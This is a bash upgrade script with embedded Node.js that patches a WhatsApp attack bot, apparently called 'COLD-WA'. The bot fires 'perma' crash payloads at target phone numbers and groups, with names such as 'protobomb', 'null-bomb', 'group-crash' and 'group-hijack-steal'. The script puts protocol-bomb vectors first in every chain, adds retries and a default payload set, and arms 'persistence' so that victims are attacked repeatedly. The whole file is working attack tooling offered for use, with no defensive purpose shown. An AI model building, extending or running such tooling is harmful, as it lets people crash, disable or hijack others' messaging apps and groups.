#!/bin/bash
set -e
cd "$(dirname "$0")"
echo "⛧ COLD-WA UPGRADE 2 — sharpening"

node << 'NODE_EOF'
const fs = require('fs');
let s = fs.readFileSync('multivector.js','utf8');
if (s.includes('// UPGRADE2')) { console.log('multivector already upgraded'); process.exit(0); }

// 1. add the orphan perma bugs to MULTI
const missingBugs = {
  'blank-perma':   ['proto5','proto6','proto7','protobomb','xaudio','xvid','sticker-1','sticker-2','freeze'],
  'android-perma': ['proto5','proto6','proto7','protobomb','xaudio','xvid','sticker-1','sticker-2','freeze','bulldozer','combo2','combo3'],
  'ios-perma':     ['doc-bomb','protobomb','ios-spoof','ios-location','carousel-broadcast','carousel-quoted','null-bomb','button-bomb','triple-list'],
  'group-perma':   ['group-steal','group-hijack-steal','group-crash','channel-crash','target-lock','group-presence','group-watch']
};

const multiMatch = s.match(/const MULTI = \{([\s\S]*?)\n\};/);
if (multiMatch && !multiMatch[1].includes("'blank-perma'")) {
  const extra = Object.entries(missingBugs)
    .map(([k,v]) => `  '${k}': [${v.map(x=>`'${x}'`).join(',')}]`)
    .join(',\n');
  s = s.replace(/(const MULTI = \{[\s\S]*?)(\n\};)/, `$1,\n${extra}$2`);
}

// 2. add the same bugs to EXTRA_VECTORS with fallbacks
const extraMatch = s.match(/const EXTRA_VECTORS = \{([\s\S]*?)\n\};/);
if (extraMatch && !extraMatch[1].includes("'blank-perma'")) {
  const extra = Object.entries(missingBugs)
    .map(([k,v]) => `  '${k}': [${v.map(x=>`'${x}'`).join(',')}, 'carousel-broadcast', 'null-bomb', 'button-bomb']`)
    .join(',\n');
  s = s.replace(/(const EXTRA_VECTORS = \{[\s\S]*?)(\n\};)/, `$1,\n${extra}$2`);
}

// 3. spine-first helper — proto vectors always lead every chain
s = s.replace(/let _pCache = null;/, `const SPINE = ['proto5','proto6','proto7','protobomb'];
function spineFirst(arr) { return [...arr.filter(v => SPINE.includes(v)), ...arr.filter(v => !SPINE.includes(v))]; }
let _pCache = null;`);

// 4. fireMultiWithRetry — spine-first ordering
s = s.replace(/const vecs = MULTI\[bugName\] \|\| \[\];/, 'const vecs = spineFirst(MULTI[bugName] || []);');
s = s.replace(/const extras = EXTRA_VECTORS\[bugName\] \|\| \[\];/, 'const extras = spineFirst(EXTRA_VECTORS[bugName] || []);');

// 5. default fallback if bugId still unknown — use proto spine + apocalypse
s = s.replace(
  /if \(num\.length < 8 \|\| num\.length > 15\) return \{ fired: 0, total: 0, still_up: true \};/,
  `if (num.length < 8 || num.length > 15) return { fired: 0, total: 0, still_up: true };
  if (!vecs.length) {
    console.log('[mv] WARN unknown bugId '+bugName+' → default spine');
    vecs = spineFirst(['proto5','proto6','proto7','protobomb']);
  }`
);

s = s.replace(/const MULTI = \{/, '// UPGRADE2\nconst MULTI = {');
fs.writeFileSync('multivector.js', s);
console.log('✓ multivector: perma bugs added + spine-first + default fallback');
NODE_EOF

node << 'NODE_EOF'
const fs = require('fs');
let s = fs.readFileSync('safe-fire.js','utf8');
if (s.includes('// UPGRADE2')) { console.log('safe-fire already upgraded'); process.exit(0); }

s = s.replace(
  /const mv = require\('\.\/multivector'\);\s*return mv\.fireMulti\(sock, bugId, args, msg\);/,
  `const mv = require('./multivector');
  const res = await mv.fireMultiWithRetry(sock, bugId, args, msg);
  const PERSISTENT = ['armageddon','mega','group-perma','ios-perma','android-perma','blank-perma'];
  if (PERSISTENT.includes(bugId)) {
    try {
      const p = require('./persistence');
      p.mark(target, bugId);
      console.log('[safe-fire] armed persistence ' + target + ' → ' + bugId);
    } catch(e) {}
  }
  return res;`
);

s = '// UPGRADE2\n' + s;
fs.writeFileSync('safe-fire.js', s);
console.log('✓ safe-fire: fireMultiWithRetry + auto-arm for persistent bugs');
NODE_EOF

node << 'NODE_EOF'
const fs = require('fs');
let s = fs.readFileSync('persistence.js','utf8');
if (s.includes('// UPGRADE2')) { console.log('persistence already upgraded'); process.exit(0); }

s = s.replace(
  /await mv\.fireMulti\(_sock, info\.bugId, \[target\], null\);/,
  `await mv.fireMultiWithRetry(_sock, info.bugId, [target], null);`
);

s = '// UPGRADE2\n' + s;
fs.writeFileSync('persistence.js', s);
console.log('✓ persistence: fireMultiWithRetry');
NODE_EOF

echo ""
echo "⛧ UPGRADE 2 DONE"
echo "next: node index.js"
